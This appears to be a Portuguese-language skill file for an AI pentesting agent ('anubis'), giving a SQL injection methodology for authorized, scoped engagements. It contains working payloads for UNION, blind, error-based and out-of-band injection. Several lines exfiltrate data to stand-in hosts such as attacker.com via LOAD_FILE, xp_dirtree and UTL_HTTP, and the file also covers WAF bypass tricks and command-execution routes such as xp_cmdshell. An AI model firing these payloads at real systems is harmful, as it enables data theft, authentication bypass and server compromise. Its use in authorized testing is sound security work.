---
name: sql-injection
description: SQLi do mundo real - UNION, cega booleana e temporal, baseada em erro, out-of-band e as bordas de ORM e query-builder - extraindo pelo oraculo mais silencioso e validando exatamente onde a query e montada
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# SQL Injection

> Uso autorizado apenas. O que esta aqui so vale dentro do escopo e das regras de engajamento carregados em ``anubis.guard``. Alvo fora de escopo, voce para na hora.

## Quando usar
Em todo lugar onde input do usuario entra numa query SQL por concatenacao. Esqueca que SQLi e so o `' OR 1=1--` de tutorial: hoje a exploracao mora nas diferencas de parser entre bancos, nas bordas de ORM e query-builder, nas superficies JSON/JSONB/CTE e nos canais cegos e out-of-band. Regra de bolso: toda string montada a mao dentro de SQL e culpada ate provar que foi parametrizada.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``). O alvo tem que estar in-scope antes de qualquer disparo.
- Sandbox ativo e proxy de evidencia de pe sempre que houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``). Em `quiet`, nada de `SLEEP(10)` nem dump de tabela inteira.

## Procedimento
A sequencia que eu sigo: descubro a forma da query, decido se meu input cai em identificador ou em valor, confirmo a classe de injecao pelo oraculo mais discreto que tiver, monto um canal de extracao e so depois pivoto para metadata e para as tabelas que valem a pena. SQLi fura justamente onde a autorizacao e a montagem da query se descolam do que o dev imaginou.

Antes de mandar payload: mapeie onde o valor aparece de volta (eco direto, mensagem de erro, contagem de resultados, header, redirect). Esse ponto de reflexao define qual oraculo e viavel e economiza dezenas de requests as cegas.

### Superficie

Os bancos relacionais de sempre (MySQL/MariaDB, PostgreSQL, MSSQL, Oracle, e cada vez mais SQLite e CockroachDB) e as superficies mais novas: operadores JSON/JSONB, full-text, geoespacial, window function, CTE e lateral join. Caminhos de integracao que concentram bug: ORM, query builder, stored procedure, servidor de busca, exporters de relatorio. O input chega por path, query string, body, header e cookie em encodings misturados (URL, JSON, XML, multipart). Separe sempre identificador (nome de tabela ou coluna, precisa de quoting) de valor (literal, precisa de aspas ou CAST): o vetor muda completamente. Os pontos de atrito que mais rendem na pratica: `whereRaw`/`orderByRaw`, template de string dentro de ORM, coercao de JSON, operador de containment de array, endpoint batch e gerador de relatorio que embute o filtro cru.

Dois lugares que a galera esquece: o parametro de `ORDER BY`/`sort` (quase nunca da pra parametrizar nome de coluna, entao vira injecao de identificador na cara) e os campos de paginacao `LIMIT`/`OFFSET`.

### Canais de deteccao

- **Erro:** provoque erro de tipo, constraint ou parser que cuspa stack, versao ou caminho. Mais rapido e mais barato que tempo quando a app devolve erro verboso.
- **Booleano:** dispare dois requests que diferem so na verdade do predicado e compare status, body, length, ETag e ordem dos resultados. Fixe tudo que varia por conta propria antes de confiar na diferenca.
- **Tempo:** `SLEEP`/`pg_sleep`/`WAITFOR`, sempre com gating por subselect para o delay nao morrer no jitter da rede. Rode cada medida duas ou tres vezes e compare com um request de controle que nao dispara o sleep.
- **Out-of-band:** callback DNS/HTTP pela primitiva do proprio DBMS. E o canal mais discreto e o unico que contorna caminho de resposta estrito (query sem eco, resultado jogado numa fila, job assincrono).

### Primitivas por DBMS

**MySQL:** `@@version`, `database()`, `user()`; erro via `extractvalue()`/`updatexml()` (jogue o dado dentro do XPath e ele volta na mensagem de erro) e funcoes JSON; `LOAD_FILE()` e `INTO DUMPFILE/OUTFILE` (exige privilegio FILE e `secure_file_priv` permissivo); OOB por `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`; tempo com `SLEEP(n)`/`BENCHMARK`. Lembre que `information_schema` guarda todo o catalogo e que no MySQL `0x...` e literal de string: `0x61646d696e` = `admin` sem precisar de aspas.

**PostgreSQL:** `version()`, `current_user`, `current_database()`; erro por cast invalido (`::int` em texto nao numerico) ou divisao por zero, e `xpath()` do xml2; OOB por `COPY (program ...)` (que ja e RCE direta se voce for superuser), dblink/FDW ou a extensao http; `pg_sleep(n)`; arquivo via `COPY` (superuser), `lo_import`/`lo_export`; JSONB com `->`, `->>`, `@>`, `?|` e lateral/CTE para extracao cega. Concatenacao e `||`, nao `+`: erro comum que entrega payload invalido.

**MSSQL:** `@@version`, `db_name()`, `system_user`; OOB por `xp_dirtree`/`xp_fileexist` e HTTP via `sp_OACreate` se estiver habilitado; execucao por `xp_cmdshell` (quase sempre desligado, mas reativavel por `sp_configure` com privilegio) e `OPENROWSET`; `WAITFOR DELAY '0:0:5'`; erro por convert/parse e vazamento compacto via `FOR XML PATH`. MSSQL empilha query separada por `;`, entao stacked queries (um `; UPDATE ...` depois do SELECT) costumam passar.

**Oracle:** banner de `v$version`, `ora_database_name`, `user`; OOB por `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE`; `dbms_lock.sleep(n)`; erro por `to_number`/`to_date` e `XMLType` (bom canal baseado em erro); arquivo por `UTL_FILE` com objeto de diretorio. Oracle exige `FROM`, entao cole `FROM dual` em todo subselect escalar.

### Classes de bug

**UNION.** Ache a contagem de colunas com `ORDER BY n` subindo ate quebrar, ou com `UNION SELECT null,null,...` ajustando o numero de `null`. Depois alinhe os tipos com `CAST`/`CONVERT` forcando tudo para text ou json no render. Localize quais colunas aparecem na pagina injetando um marcador conhecido em cada posicao. Se UNION esta filtrado ou a query nao devolve as colunas de volta, caia para erro ou cego.

**Cega.** Ramifique num predicado de 1 bit com `SUBSTRING`/`ASCII`, `LEFT`/`RIGHT` ou operador JSON/array, e use busca binaria no espaco de caracteres para extrair cada byte em ~7 requests em vez de 100+. Codifique a saida em hex ou base64 para normalizar caracteres chatos. Para cega temporal, condicione o delay dentro de subquery para nao travar a query inteira:
```sql
AND (SELECT CASE WHEN (predicate) THEN pg_sleep(0.5) ELSE 0 END)
```
No MySQL o equivalente e `AND IF((predicate), SLEEP(0.5), 0)`; no MSSQL, `IF (predicate) WAITFOR DELAY '0:0:1'`.

**Baseada em erro.** Quando a app vaza a mensagem de erro, voce extrai dado dentro do texto do erro sem precisar de UNION nem de canal cego. MySQL: `extractvalue(1,concat(0x7e,(SELECT @@version)))`. MSSQL: force conversao com `CONVERT(int,(SELECT @@version))`. Postgres: `CAST((SELECT version()) AS int)`. E o canal mais rapido que existe quando esta disponivel.

**Out-of-band.** `xp_dirtree \\\\<data>.attacker.tld\\a` (MSSQL), `UTL_HTTP.REQUEST('http://<data>.attacker')` (Oracle), `LOAD_FILE` com caminho UNC (MySQL), `COPY ... TO PROGRAM` ou a extensao http no Postgres. Embuta o dado num label DNS ou numa query HTTP. Canal obrigatorio quando a query nao reflete nada e nao da pra medir tempo com confianca.

**Escrita.** Bypass de autenticacao por tautologia OR ou subselect na checagem de login; mudanca de role/plan/flag quando o UPDATE e injetavel; file write por `INTO OUTFILE`/`COPY TO`/`xp_cmdshell`; abuso de job ou procedure quando a permissao deixa. Em alvo real, mexer em dado e muito mais arriscado que ler: confirme com o RoE antes de qualquer INSERT/UPDATE/DELETE e prefira provar a escrita num registro descartavel que voce mesmo criou.

**ORM e query builder.** As APIs perigosas de sempre (`whereRaw`/`orderByRaw`, interpolacao direta em LIKE/IN/ORDER), injecao pelo quoting de identificador, operador de containment JSON exposto com fragmento cru, e parametrizacao parcial que liga o valor mas deixa o operador ou a lista `IN (...)` sem bind. ORM nao e garantia de nada: trate como wrapper fino e procure o ponto onde o dev caiu no metodo "raw".

**Contextos incomuns.** `CASE WHEN` em ORDER BY/GROUP BY/HAVING como canal booleano (a ordem dos resultados vira o seu bit); injecao no OFFSET para timing ou mudanca de formato de pagina; helpers de full-text (`MATCH AGAINST` no MySQL, `to_tsquery` no Postgres); geracao de erro por documento XML/JSON malformado. Segunda ordem tambem entra aqui: o payload e salvo limpo numa request e so dispara quando outra funcionalidade le aquele valor e o concatena em SQL, entao teste persistindo um marcador e caçando onde ele reaparece.

### Bypass

Whitespace com `/**/`, comentario, quebra de linha, tab e o espaco ideografico (`0xe3 0x80 0x80`); divisao de palavra-chave (`UN/**/ION`, `U%4eION`, troca de caixa onde o WAF compara case-sensitive); truque numerico (notacao cientifica, hex `0x61646d696e`); encoding (URL duplo, mistura de Unicode NFKC/NFD, `char()`/`CONCAT_ws`); e relocacao de clausula por subselect, derived table, CTE (`WITH`) ou lateral join para esconder o formato que o WAF espera. Quando um caractere e filtrado, procure o equivalente: comentario `#` vs `-- ` vs `/**/`, aspas simples vs hex vs `CHAR()`, espaco vs `/**/` vs parentese. Mantenha um request que passa pelo WAF mas falha no banco como controle, assim voce sabe que esta mirando o parser certo.

### Validacao

1. Oraculo confiavel (erro, booleano, tempo ou OAST) com controle provado: alterne o predicado para verdadeiro e falso e mostre a resposta mudando junto.
2. Metadata verificavel extraida pelo canal estabelecido (versao, usuario atual, nome do banco).
3. Alvo nao trivial recuperado ou modificado dentro do escopo (uma linha de tabela, uma flag de role).
4. Requests reproduziveis que diferem so no fragmento injetado, salvos verbatim.
5. Quando couber, bypass de defesa em profundidade documentado (WAF ligado e ainda assim explotavel por variante).

Na pratica: escolha o oraculo discreto primeiro e fuja de sleep longo; normalize a resposta (length, ETag, digest) para cortar variancia antes de confiar num booleano; audite `whereRaw`/`orderByRaw` como wrapper fino; use CTE ou derived table para contrabandear expressao quando o filtro bloqueia SELECT direto; e trate os operadores JSON/JSONB do Postgres e as funcoes JSON do MySQL como side channel de extracao.

### Falsos positivos

- Erro generico sem relacao nenhuma com parsing SQL ou constraint.
- Tamanho de resposta estavel por causa de templating, nao pela verdade do predicado.
- Delay de rede ou CPU sem relacao com a funcao que voce injetou (por isso o request de controle existe).
- Query comprovadamente parametrizada, sem concatenacao, confirmada por code review.

### Impacto

Exfiltracao direta de dado e exposicao regulatoria, bypass de autenticacao e autorizacao por predicado manipulado, acesso a arquivo ou execucao de comando no servidor conforme a plataforma e o privilegio, e impacto persistente em supply chain quando dado, job ou procedure sao modificados.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (o par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
